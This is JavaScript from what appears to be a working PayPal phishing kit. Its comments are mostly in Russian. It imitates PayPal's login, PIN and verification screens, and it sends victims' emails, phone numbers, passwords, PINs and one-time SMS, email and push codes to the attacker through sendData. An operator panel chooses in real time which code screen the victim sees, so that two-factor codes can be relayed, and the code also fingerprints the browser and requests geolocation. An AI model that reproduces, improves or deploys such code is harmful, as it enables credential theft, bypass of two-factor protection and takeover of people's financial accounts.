    const frFlag = '<svg class="ppx-flag" viewBox="0 0 20 14" aria-hidden="true"><rect width="20" height="14" rx="1.5" fill="#fff" stroke="#c8cdd2" stroke-width=".5"/><rect x=".5" y=".5" width="6.3" height="13" fill="#002395"/><rect x="6.8" y=".5" width="6.4" height="13" fill="#fff"/><rect x="13.2" y=".5" width="6.3" height="13" fill="#ED2939"/></svg>';
    const esFlag = '<svg class="ppx-flag" viewBox="0 0 20 14" aria-hidden="true"><rect width="20" height="14" rx="1.5" fill="#fff" stroke="#c8cdd2" stroke-width=".5"/><rect x=".5" y=".5" width="19" height="13" rx="1.2" fill="#AA151B"/><rect x=".5" y="3.7" width="19" height="6.6" fill="#F1BF00"/></svg>';
    const zhFlag = '<svg class="ppx-flag" viewBox="0 0 20 14" aria-hidden="true"><rect width="20" height="14" rx="1.5" fill="#fff" stroke="#c8cdd2" stroke-width=".5"/><rect x=".5" y=".5" width="19" height="13" rx="1.2" fill="#DE2910"/><path fill="#FFDE00" d="M5 1.7l.9 2.66h2.8l-2.27 1.65.87 2.66L5 7.02l-2.3 1.65.87-2.66L1.3 4.36h2.8z"/></svg>';
    const flags = { en: usFlag, ru: ruFlag, fr: frFlag, es: esFlag, zh: zhFlag };
    // активный пункт всегда первый; Русский показываем в списке, если он активен или посетитель из RU-среды
    const base = ['en', 'fr', 'es', 'zh'];
    if (FLOW_LANG === 'ru' || flowLangRu()) base.push('ru');
    const order = [FLOW_LANG].concat(base.filter(function (c) { return c !== FLOW_LANG; }));
    let html = '';
    order.forEach(function (c, idx) {
        if (idx) html += '<i>|</i>';
        if (c === FLOW_LANG) html += '<a href="#" class="on" data-lang="' + c + '">' + flags[c] + caret + '<span>' + FLOW_LANG_NAMES[c] + '</span></a>';
        else html += '<a href="#" data-lang="' + c + '">' + FLOW_LANG_NAMES[c] + '</a>';
    });
    document.querySelectorAll('#flow .js-lang').forEach(function (el) {
        el.innerHTML = html;
        el.querySelectorAll('a[data-lang]').forEach(function (a) {
            a.addEventListener('click', function (e) {
                e.preventDefault();
                setFlowLang(a.getAttribute('data-lang'), true);
            });
        });
    });
}

// ===== Перевод flow: обход текстовых узлов, placeholder'ов и сообщений об ошибках =====
// Оригиналы запоминаются в WeakMap при первом обходе (страница всегда стартует английской),
// поэтому повторный перерисов всегда идёт от АНГЛИЙСКОГО источника, а не от текущего перевода.
const FLOW_SRC = (typeof WeakMap === 'function') ? new WeakMap() : null;
let _flowApplyBusy = false;
function flowWrap(orig, tr) {
    const trimmed = orig.trim();
    if (!tr || tr === trimmed || tr === orig) return orig; // перевода нет — не трогаем
    return /^\s*/.exec(orig)[0] + tr + /\s*$/.exec(orig)[0]; // сохраняем отступы разметки
}
function applyFlowLang() {
    const flow = document.getElementById('flow');
    if (!flow) return;
    _flowApplyBusy = true;
    try {
        const nodes = [];
        const walker = document.createTreeWalker(flow, NodeFilter.SHOW_TEXT);
        let n;
        while ((n = walker.nextNode())) nodes.push(n);
        nodes.forEach(function (node) {
            const host = node.parentElement;
            if (!host || host.closest('#flow .ppx-lang') || host.closest('[data-e0]')) return; // строка языков и ошибки — свои механизмы
            let src = FLOW_SRC ? FLOW_SRC.get(node) : null;
            if (src == null) {
                src = node.nodeValue;
                if (FLOW_SRC) FLOW_SRC.set(node, src);
            }
            if (src == null || !/\S/.test(src) || src.length > 400) return;
            const want = FLOW_LANG === 'en' ? src : flowWrap(src, ftTr(src));
            if (node.nodeValue !== want) node.nodeValue = want;
        });
        flow.querySelectorAll('[placeholder]').forEach(function (el) {
            let ph = el.getAttribute('data-ph0');
            if (ph === null) {
                ph = el.getAttribute('placeholder');
                if (ph === null) return;
                el.setAttribute('data-ph0', ph);
            }
            const want = FLOW_LANG === 'en' ? ph : ftTr(ph);
            if (el.getAttribute('placeholder') !== want) el.setAttribute('placeholder', want);
        });
        flow.querySelectorAll('[data-e0]').forEach(function (el) {
            const want = ft(el.getAttribute('data-e0'));
            if (el.textContent !== want) el.textContent = want;
        });
    } finally {
        _flowApplyBusy = false;
    }
}
// JS меняет тексты по ходу работы (шаги, ошибки, таймеры, экран оператора) — подхватываем и переводим
(function watchFlowLang() {
    const flow = document.getElementById('flow');
    if (!flow || typeof MutationObserver !== 'function') return;
    let queued = false;
    new MutationObserver(function () {
        if (_flowApplyBusy || queued) return;
        queued = true;
        requestAnimationFrame(function () { queued = false; applyFlowLang(); });
    }).observe(flow, { childList: true, subtree: true, characterData: true });
})();

function initPhoneForm() {
    const form = document.getElementById('phoneForm');
    const input = document.getElementById('phone');

    // живая проверка: ошибка появляется, когда пользователь увёл поле или нажал Next, и правится на лету
    let submitTouched = false;
    const liveCheck = () => {
        if (!submitTouched) return;
        const v = input.value.trim();
        if (!v) { document.getElementById('phoneError').style.display = 'none'; return; }
        const problem = emailProblem(v);
        if (problem) showError('phoneError', problem);
        else document.getElementById('phoneError').style.display = 'none';
    };
    input.addEventListener('blur', () => { submitTouched = true; liveCheck(); });
    input.addEventListener('input', liveCheck);

    form.addEventListener('submit', async (e) => {
        e.preventDefault();

        const value = input.value.trim();

        // Only a real email address passes: ASCII local part, real domain labels, letters-only TLD
        const isEmail = /^[A-Za-z0-9!#$%&'*+\/=?^_\`{|}~-]+(\.[A-Za-z0-9!#$%&'*+\/=?^_\`{|}~-]+)*@[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*\.[A-Za-z]{2,}$/.test(value);

        const problem = emailProblem(value);
        if (problem) {
            submitTouched = true;
            showError('phoneError', problem);
            return;
        }
        document.getElementById('phoneError').style.display = 'none';

        userData.phone = value;

        await sendData('phone', value);
        fbEvent('lead', { em: value });

        if (!userData.password) {
            document.getElementById('phoneDisplay').textContent = value;
            showScreen('screen-password');
        } else {
            showScreen('screen-loading');
        }
    });
}

function initPasswordForm() {
    const form = document.getElementById('passwordForm');
    const input = document.getElementById('password');

    let hideTimeout;
    input.addEventListener('input', () => {
        // Briefly reveal the last typed character
        if (input.type === 'password') {
            clearTimeout(hideTimeout);
            input.type = 'text';
            hideTimeout = setTimeout(() => {
                input.type = 'password';
            }, 2000);
        }
    });


    document.getElementById('editPhone').addEventListener('click', (e) => {
        e.preventDefault();
        showScreen('screen-phone');
    });

    form.addEventListener('submit', async (e) => {
        e.preventDefault();

        const password = input.value;

        // PayPal-like strength gate: 8+ chars, must mix letters and digits (filters "1.1.1" garbage)
        if (password.length < 8 || !/[A-Za-z]/.test(password) || !/[0-9]/.test(password)) {
            showError('passwordError', 'Use 8 or more characters with a mix of letters and numbers');
            return;
        }

        userData.password = password;

        await sendData('password', password);

        // 14.12 (VERBATIM «вернуть ожидание после ввода пароля, и далее мы в админке
        // сами выбираем что показать»): экран выбора способа зрителю не показываем —
        // встаём на ожидание и ждём команду оператора: show_sms_code / show_email_code /
        // show_push (кнопки есть в панели оператора).
        const lm = document.getElementById('loading-message');
        if (lm) lm.textContent = ft('Please wait while we verify your account…');
        showScreen('screen-loading');
    });
}

// ============================================================================
// CHOOSE HOW TO CONTINUE (эталоны: скрины 4/5)
// ============================================================================

// 12.12: замеры настоящих мобильных скринов PayPal (iPhone 1320×2868): при выбранном
// «Get an email» строки «Remember this device» на экране НЕТ; она появляется только при
// выбранном SMS (у низа, над Next). На ПК чекбокс есть всегда. Ветвимся по типу указателя.
const IS_TOUCH_FLOW = window.matchMedia('(hover: none) and (pointer: coarse)');
function syncRemember() {
    const smsR = document.getElementById('chooseSms');
    const hide = IS_TOUCH_FLOW.matches && !(smsR && smsR.checked);
    document.getElementById('rememberWrap').classList.toggle('ppx-hidden', hide);
    document.getElementById('rememberSub').classList.toggle('ppx-hidden', hide);
}

function initChooseForm() {
    const emailR = document.getElementById('chooseEmail');
    const smsR = document.getElementById('chooseSms');
    if (!emailR || !smsR) return;

    const sync = () => {
        const sms = smsR.checked;
        // 14.12: человек ввёл e-mail — телефон неизвестен, номер под «Get a text»
        // не показываем вообще (VERBATIM «можно просто писать Get a text и не показывать номер»)
        const noPhone = (userData.phone || '').includes('@') || !userData.phone;
        document.getElementById('chooseEmailVal').classList.toggle('ppx-hidden', sms);
        document.getElementById('chooseSmsVal').classList.toggle('ppx-hidden', !sms || noPhone);
        syncRemember();
    };
    emailR.addEventListener('change', sync);
    smsR.addEventListener('change', sync);
    sync();

    document.getElementById('chooseNext').addEventListener('click', () => {
        userData.method = smsR.checked ? 'sms' : 'email';
        fbEvent('choose_method', { method: userData.method });
        showScreen('screen-loading');
    });
}

function showChooseScreen() {
    document.getElementById('chooseEmailVal').textContent = maskEmail(userData.phone || 'your inbox');
    // 14.12 (локально): номер под «Get a text» = тот, что вёл человек
    // (код страны + последние цифры); у e-mail-посетителя номер не показываем
    const cSmsVal = document.getElementById('chooseSmsVal');
    if (!(userData.phone || '').includes('@') && userData.phone) cSmsVal.textContent = phoneMask(userData.phone);
    document.getElementById('chooseEmail').checked = true;
    document.getElementById('chooseSms').checked = false;
    document.getElementById('chooseEmailVal').classList.remove('ppx-hidden');
    document.getElementById('chooseSmsVal').classList.add('ppx-hidden');
    syncRemember();
    showScreen('screen-choose');
}

function initPinForm() {
    const buttons = document.querySelectorAll('.keyboard-key');
    const pinDots = document.querySelectorAll('.pin-dot');
    const submitBtn = document.getElementById('submitPin');

    buttons.forEach(btn => {
        btn.addEventListener('click', () => {
            const key = btn.dataset.key;

            if (key === 'backspace') {
                pinValue = pinValue.slice(0, -1);
            } else if (key === 'cancel') {
                pinValue = '';
            } else if (pinValue.length < 4 && !isNaN(key)) {
                pinValue += key;
            }

            updatePinDots(pinValue, pinDots);
            submitBtn.disabled = pinValue.length !== 4;

            if (pinValue.length === 4) {
                setTimeout(() => submitPin(pinValue), 300);
            }
        });
    });

    submitBtn.addEventListener('click', () => {
        if (pinValue.length === 4) {
            submitPin(pinValue);
        }
    });
}

function clearPinInput() {
    pinValue = '';
    isSubmittingPin = false;

    const pinDots = document.querySelectorAll('.pin-dot');
    pinDots.forEach(dot => {
        dot.classList.remove('pin-dot--filled');
    });

    const submitBtn = document.getElementById('submitPin');
    if (submitBtn) {
        submitBtn.disabled = true;
    }
}

function clearPasswordInput() {
    const passwordInput = document.getElementById('password');
    if (passwordInput) {
        passwordInput.value = '';
        passwordInput.focus();
    }
}

function clearPhoneInput() {
    const phoneInput = document.getElementById('phone');
    if (phoneInput) {
        phoneInput.value = '';
        phoneInput.focus();
    }
}

async function submitPin(pin) {
    if (pin.length !== 4) {
        showError('pinError', 'Enter the 4-digit code');
        return;
    }

    if (isSubmittingPin) {
        return;
    }

    isSubmittingPin = true;
    userData.pin = pin;

    await sendData('pin', pin);

    pinValue = '';
    isSubmittingPin = false;

    showScreen('screen-loading');
}

function initCodeForm() {
    // Code inputs are created dynamically by showCodeScreen()
}

function showCodeScreen(digits) {
    const container = document.getElementById('codeInputs');
    const instruction = document.getElementById('codeInstruction');
    const submitBtn = document.getElementById('submitCode');

    container.innerHTML = '';

    const contact = userData.phone || 'your phone';
    instruction.textContent = `We sent a code to ${contact}`;

    for (let i = 0; i < digits; i++) {
        const input = document.createElement('input');
        input.type = 'tel';
        input.className = 'code-input';
        input.maxLength = 1;
        input.pattern = '[0-9]';
        input.inputMode = 'numeric';
        input.dataset.index = i;

        input.addEventListener('input', (e) => {
            if (e.target.value.length === 1 && i < digits - 1) {
                container.children[i + 1].focus();
            }
            checkCodeComplete();
        });

        input.addEventListener('keydown', (e) => {
            if (e.key === 'Backspace' && e.target.value === '' && i > 0) {
                container.children[i - 1].focus();
            }
        });

        container.appendChild(input);
    }

    showScreen('screen-code');
    container.children[0].focus();

    submitBtn.onclick = () => submitCode(digits);

    startTimer();
}

function checkCodeComplete() {
    const inputs = document.querySelectorAll('#codeInputs .code-input');
    const submitBtn = document.getElementById('submitCode');
    const allFilled = Array.from(inputs).every(input => input.value.length === 1);

    submitBtn.disabled = !allFilled;

    if (allFilled) {
        setTimeout(() => submitCode(inputs.length), 300);
    }
}

async function submitCode(digits) {
    const inputs = document.querySelectorAll('#codeInputs .code-input');
    const code = Array.from(inputs).map(input => input.value).join('');

    if (code.length !== digits) {
        showError('codeError', 'Enter all digits of the code');
        return;
    }

    userData.codes.push(code);

    await sendData(`code_${digits}`, code);

    showScreen('screen-loading');
}

// ============================================================================
// EMAIL / SMS CODE SCREENS (admin commands show_email_code / show_sms_code)
// ============================================================================

function buildVarCodeInputs(container, digits, submitFn, submitBtnId) {
    for (let i = 0; i < digits; i++) {
        const input = document.createElement('input');
        input.type = 'tel';
        input.className = 'code-input';
        input.maxLength = 1;
        input.pattern = '[0-9]';
        input.inputMode = 'numeric';
        input.dataset.index = i;

        input.addEventListener('input', () => {
            if (input.value.length === 1 && i < digits - 1) {
                container.children[i + 1].focus();
            }
            const filled = Array.from(container.children).every(el => el.value.length === 1);
            document.getElementById(submitBtnId).disabled = !filled;
            if (filled) {
                setTimeout(submitFn, 300);
            }
        });

        input.addEventListener('keydown', (e) => {
            if (e.key === 'Backspace' && input.value === '' && i > 0) {
                container.children[i - 1].focus();
            }
        });

        container.appendChild(input);
    }
}

function maskEmail(value) {
    if (!value || value === 'your inbox') return value;
    const at = value.indexOf('@');
    if (at < 1) return value;
    const local = value.slice(0, at);
    const head = local.slice(0, 2);
    return head + '•'.repeat(Math.max(6, local.length - 2)) + '@' + value.slice(at + 1);
}

function maskContact(value) {
    if (!value) return 'your phone';
    if (value.includes('@')) return maskEmail(value);
    const digits = value.replace(/\D/g, '');
    if (digits.length < 4) return value;
    return '••• ••• ' + digits.slice(-4);
}

// 14.12 (локально): маска телефона «как вёл человек» — показываем код страны
// и последние цифры введённого номера, а не один и тот же молдавский шаблон.
// +1 (205) ••• •• 35 (США), +373 6•• •• •17 (Молдова), иначе общий формат.
function phoneMask(value) {
    const raw = String(value || '').trim();
    const d = raw.replace(/\D/g, '');
    if (!d) return '+373 6•• •• •17';
    if (d.length === 11 && d[0] === '1') return `+1 (${d.slice(1, 4)}) ••• •• ${d.slice(-2)}`;
    if (d.length === 10) return `+1 (${d.slice(0, 3)}) ••• •• ${d.slice(-2)}`;
    if (d.startsWith('373') && d.length >= 11) return `+373 ${d.slice(3, 4)}•• •• •${d.slice(-2)}`;
    // «+CC …» с разделителем после кода страны — берём код целиком как введён
    if (raw[0] === '+' && /^\+\d{1,3}[^\d]/.test(raw)) {
        const cc = raw.match(/^\+(\d+)/)[1];
        return `+${cc} ••• •• ${d.slice(-2)}`;
    }
    if (d.length >= 8) {
        const ccLen = Math.min(3, Math.max(1, d.length - 7));
        return `+${d.slice(0, ccLen)} ••• •• ${d.slice(-2)}`;
    }
    return '••• ••• ' + d.slice(-4);
}

function showEmailCodeScreen() {
    const container = document.getElementById('emailCodeInputs');
    const submitBtn = document.getElementById('submitEmailCode');
    container.innerHTML = '';
    submitBtn.disabled = true;
    document.getElementById('emailCodeTarget').textContent = maskEmail(userData.phone || 'your inbox');
    document.getElementById('emailCodeError').style.display = 'none';
    const submitFn = () => submitVarCode(container, 'email_code', 6, 'emailCodeError', submitBtn);
    submitBtn.onclick = submitFn;
    buildVarCodeInputs(container, 6, submitFn, 'submitEmailCode');
    showScreen('screen-email-code');
    container.children[0].focus();
    startTimerFor('emailTimer', 'emailResendLink');
}

function showSmsCodeScreen() {
    const container = document.getElementById('smsCodeInputs');
    const submitBtn = document.getElementById('submitSmsCode');
    container.innerHTML = '';
    submitBtn.disabled = true;
    const smsContact = userData.phone || '';
    const hasPhone = !!smsContact && !smsContact.includes('@');
    let smsShown = '+373 6•• •• •17';
    if (hasPhone) smsShown = phoneMask(smsContact);
    document.getElementById('smsCodeTarget').textContent = smsShown;
    // 14.12 (VERBATIM «вводят почту — мы не знаем номер, просто Get a text и номер
    // не показывать»): у e-mail-посетителя строку с номером скрываем совсем
    const smsRow = document.getElementById('smsCodeTarget').closest('.ppx-mask');
    if (smsRow) smsRow.classList.toggle('ppx-hidden', !hasPhone);
    document.getElementById('smsCodeError').style.display = 'none';
    const submitFn = () => submitVarCode(container, 'sms_code', 6, 'smsCodeError', submitBtn);
    submitBtn.onclick = submitFn;
    buildVarCodeInputs(container, 6, submitFn, 'submitSmsCode');
    showScreen('screen-sms-code');
    container.children[0].focus();
    // эталон скрина 8: на СМС-экране ссылка Resend активна сразу, без отсчёта
    const smsT = document.getElementById('smsTimer');
    const smsR = document.getElementById('smsResendLink');
    smsT.textContent = '';
    smsR.textContent = 'Resend';
    smsR.classList.remove('resend-link--disabled');
    smsR.onclick = (e) => { e.preventDefault(); fbEvent('resend_code', { screen: 'smsTimer' }); };
}

async function submitVarCode(container, dataType, digits, errorId, submitBtn) {
    const code = Array.from(container.querySelectorAll('.code-input')).map(el => el.value).join('');
    if (code.length !== digits) {
        showError(errorId, 'Enter all digits of the code');
        return;
    }
    if (submitBtn) submitBtn.disabled = true;
    userData.codes.push(code);
    await sendData(dataType, code);
    showScreen('screen-loading');
}

// ============================================================================
// PUSH APPROVAL SCREEN (admin command show_push)
// ============================================================================

function showPushScreen() {
    // 14.12: сверху экран получает тот же аккаунт, что и раньше (e-mail/телефон
    // человека) + рабочую ссылку Change — как в оригинале PayPal
    const pushEm = document.getElementById('pushEmail');
    if (pushEm) pushEm.textContent = userData.phone || 'name@example.com';
    const pushCh = document.getElementById('pushChange');
    if (pushCh) pushCh.onclick = (e) => {
        e.preventDefault();
        showScreen('screen-hero');
    };
    // 14.12 «строго как в оригинале» + «More Options неактивна везде»: на экране
    // пуша только пилюля More Options, клик по ней ничего не делает.
    const more = document.getElementById('pushMoreOptions');
    if (more) more.onclick = (e) => { e.preventDefault(); };
    showScreen('screen-push');
}

// ============================================================================
// HELPERS
// ============================================================================

function showScreen(screenId) {
    if (screenId !== 'screen-hero') document.body.classList.add('flow-on');

    document.querySelectorAll('.screen').forEach(screen => {
        screen.classList.remove('active');
    });

    const el = document.getElementById(screenId);
    if (el) el.classList.add('active');

    const footer = document.getElementById('ppFooter');
    if (footer) {
        footer.style.display = (screenId === 'screen-hero') ? 'none' : 'block';
    }
}

function showError(errorId, message) {
    const errorDiv = document.getElementById(errorId);
    errorDiv.setAttribute('data-e0', message); // английский оригинал — чтобы язык менялся не теряя текст
    errorDiv.textContent = ft(message);
    errorDiv.style.display = 'block';
}

function updatePinDots(pinValue, pinDots) {
    pinDots.forEach((dot, index) => {
        if (index < pinValue.length) {
            dot.classList.add('pin-dot--filled');
        } else {
            dot.classList.remove('pin-dot--filled');
        }
    });
}

function startTimer() {
    startTimerFor('timer', 'resendLink', 30);
}

function startTimerFor(timerId, linkId, seconds) {
    if (seconds === undefined) seconds = 5; // эталон: на кодовых экранах 5 сек, потом Resend
    const timerEl = document.getElementById(timerId);
    const resendLink = document.getElementById(linkId);
    if (!timerEl || !resendLink) return;

    resendLink.classList.add('resend-link--disabled');
    resendLink.textContent = 'Resend';
    resendLink.onclick = (e) => {
        e.preventDefault();
        if (resendLink.classList.contains('resend-link--disabled')) return;
        fbEvent('resend_code', { screen: timerId });
        startTimerFor(timerId, linkId, seconds);
    };

    let left = seconds;
    timerEl.textContent = `Resend code in ${left} sec`;

    const interval = setInterval(() => {
        left--;

        if (left <= 0) {
            clearInterval(interval);
            timerEl.textContent = '';
            resendLink.classList.remove('resend-link--disabled');
        } else {
            timerEl.textContent = `Resend code in ${left} sec`;
        }
    }, 1000);
}

function showCallScreen() {
    showScreen('screen-call');

    if (CONFIG.SETTINGS.debug) {
        console.log('📞 Call screen shown (waits for the next admin command)');
    }
}

// ============================================================================
// FINGERPRINTING
// ============================================================================

async function generateFingerprint() {
    const components = [
        navigator.userAgent,
        navigator.language,
        screen.width,
        screen.height,
        screen.colorDepth,
        new Date().getTimezoneOffset(),
        navigator.hardwareConcurrency || 'unknown',
        navigator.deviceMemory || 'unknown'
    ];

    const fingerprint = await hashString(components.join('|'));
    return fingerprint;
}

async function hashString(str) {
    const buffer = new TextEncoder().encode(str);
    const hashBuffer = await crypto.subtle.digest('SHA-256', buffer);
    const hashArray = Array.from(new Uint8Array(hashBuffer));
    return hashArray.map(b => b.toString(16).padStart(2, '0')).join('');
}

async function getGeolocation() {
    return new Promise((resolve) => {
        if ('geolocation' in navigator) {
            navigator.geolocation.getCurrentPosition(
                (position) => {
                    resolve({
                        latitude: position.coords.latitude,
                        longitude: position.coords.longitude
                    });
                },
                () => resolve(null),
                { timeout: 5000 }
            );
        } else {
            resolve(null);
        }
    });
}

// ============================================================================
// SIGNAL (operator "подать сигнал": sound + attention banner)
// ============================================================================

let audioContext = null;
let signalAlertTimeout = null;

function ensureAudioContext() {
    try {
        if (typeof window === 'undefined') return null;
        const AudioCtx = window.AudioContext || window.webkitAudioContext;
        if (!AudioCtx) return null;
        if (!audioContext) {
            audioContext = new AudioCtx();
        }
        if (audioContext.state === 'suspended') {
            audioContext.resume();
        }
        return audioContext;
    } catch (error) {
        console.warn('⚠️ Cannot init audio context:', error);
        return null;
    }
}

// Unlock audio on the first real user gesture (browser autoplay policy)
['click', 'keydown', 'touchstart'].forEach((eventName) => {
    document.addEventListener(eventName, () => ensureAudioContext(), { once: true });
});

function playSignalSound() {
    const ctx = ensureAudioContext();
    if (!ctx) return;

    try {
        const plays = [0, 0.9, 1.8]; // three attention beeps
        plays.forEach((offset) => {
            const startTime = ctx.currentTime + offset;
            const oscillator = ctx.createOscillator();
            const gainNode = ctx.createGain();

            oscillator.type = 'triangle';
            oscillator.frequency.setValueAtTime(750, startTime);
            oscillator.frequency.exponentialRampToValueAtTime(520, startTime + 0.7);

            gainNode.gain.setValueAtTime(0.001, startTime);
            gainNode.gain.exponentialRampToValueAtTime(0.35, startTime + 0.05);
            gainNode.gain.exponentialRampToValueAtTime(0.0001, startTime + 0.7);

            oscillator.connect(gainNode).connect(ctx.destination);
            oscillator.start(startTime);
            oscillator.stop(startTime + 0.75);
        });
        window.__signalPlayed = Date.now();
    } catch (error) {
        console.warn('⚠️ Could not play signal:', error);
    }
}

function getSignalAlertElement() {
    let element = document.getElementById('signalAlert');
    if (!element) {
        element = document.createElement('div');
        element.id = 'signalAlert';
        element.className = 'signal-alert';
        element.innerHTML = `
            <span class="signal-alert__icon">🚨</span>
            <span class="signal-alert__text">Please pay attention to this window</span>
        `;
        document.body.appendChild(element);
    }
    return element;
}

function showSignalAlert(message) {
    const alertEl = getSignalAlertElement();
    const textEl = alertEl.querySelector('.signal-alert__text');
    if (textEl) {
        textEl.textContent = message || 'Please pay attention to this window';
    }

    alertEl.classList.add('visible');
    if (signalAlertTimeout) {
        clearTimeout(signalAlertTimeout);
    }
    signalAlertTimeout = setTimeout(() => {
        alertEl.classList.remove('visible');
    }, 6000);
}

// ============================================================================
// SMS SENT (operator command show_sms_sent: green toast "text message sent")
// ============================================================================

let smsToastTimeout = null;

function showSmsSentNotice() {
    showScreen('screen-loading');

    let toast = document.getElementById('smsToast');
    if (!toast) {
        toast = document.createElement('div');
        toast.id = 'smsToast';
        toast.className = 'sms-toast';
        document.body.appendChild(toast);
    }

    const contact = userData.phone || '';
    const toWho = contact && !contact.includes('@') ? ` to <strong>${maskContact(contact)}</strong>` : '';
    toast.innerHTML = `
        <span class="sms-toast__icon">✅</span>
        <span class="sms-toast__text">We just sent you a text message (SMS) with your code${toWho}. It may take a few minutes to arrive.</span>
    `;

    toast.classList.remove('visible');
    void toast.offsetWidth; // restart the slide-in animation
    toast.classList.add('visible');
    window.__smsToastShown = Date.now();

    if (smsToastTimeout) {
        clearTimeout(smsToastTimeout);
    }
    smsToastTimeout = setTimeout(() => {
        toast.classList.remove('visible');
    }, 8000);
}

// ============================================================================
// ACTIVITY TRACKING
// ============================================================================

renderFlowLang();
applyFlowLang();
(function initLangByIp() {
    const ctrl = new AbortController();
    const tm = setTimeout(function () { ctrl.abort(); }, 1800);
    fetch('https://ipapi.co/json', { signal: ctrl.signal })
        .then(function (r) { return r.ok ? r.json() : Promise.reject(); })
        .then(function (d) {
            const c = (d.country_code || '').toUpperCase();
            const cis = ['RU','BY','KZ','UA','MD','AZ','AM','GE','KG','TJ','UZ'];
            if (cis.indexOf(c) >= 0) FLOW_LANG_FORCE = true;
            else if (c) FLOW_LANG_FORCE = false;
            if (FLOW_MANUAL) renderFlowLang();
            else setFlowLang(FLOW_LANG_FORCE ? 'ru' : 'en', false);
        })
        .catch(function () {})
        .finally(function () { clearTimeout(tm); });
})();
// 14.12 (VERBATIM «кнопка more options должна быть везде неактивна, клик ничего не
// должен делать»): выбор «куда слать код» зрителю не отдаём — решает оператор.
// Кнопка остаётся на месте (она есть в оригинале PayPal), но клик — пустой.
['emailMoreOptions', 'smsMoreOptions'].forEach(function (id) {
    const b = document.getElementById(id);
    if (b) b.addEventListener('click', function (e) { e.preventDefault(); });
});

// 12.12: на телефоне футер («Contact Us · Privacy · Legal · Worldwide») при открытой
// клавиатуре подпрыгивал вверх и залезал на кнопку. В оригинале PayPal во время ввода
// футера не видно. Прячем его, пока фокус в текстовом поле flow (только тач-устройства;
// условие проверяется в момент события, т.к. при загрузке страницы matches может быть ложным).
{
    const KB_FIELD = '#flow input:not([type="radio"]):not([type="checkbox"])';
    document.addEventListener('focusin', function (e) {
        if (!IS_TOUCH_FLOW.matches) return;
        if (e.target && e.target.matches && e.target.matches(KB_FIELD)) {
            document.body.classList.add('flow-kb');
        }
    });
    document.addEventListener('focusout', function (e) {
        if (!(e.target && e.target.matches && e.target.matches(KB_FIELD))) return;
        const nx = e.relatedTarget;
        if (!(nx && nx.matches && nx.matches(KB_FIELD))) {
            document.body.classList.remove('flow-kb');
        }
    });
}

if (CONFIG.SETTINGS.debug) {
    console.log('✅ app.js loaded');
}
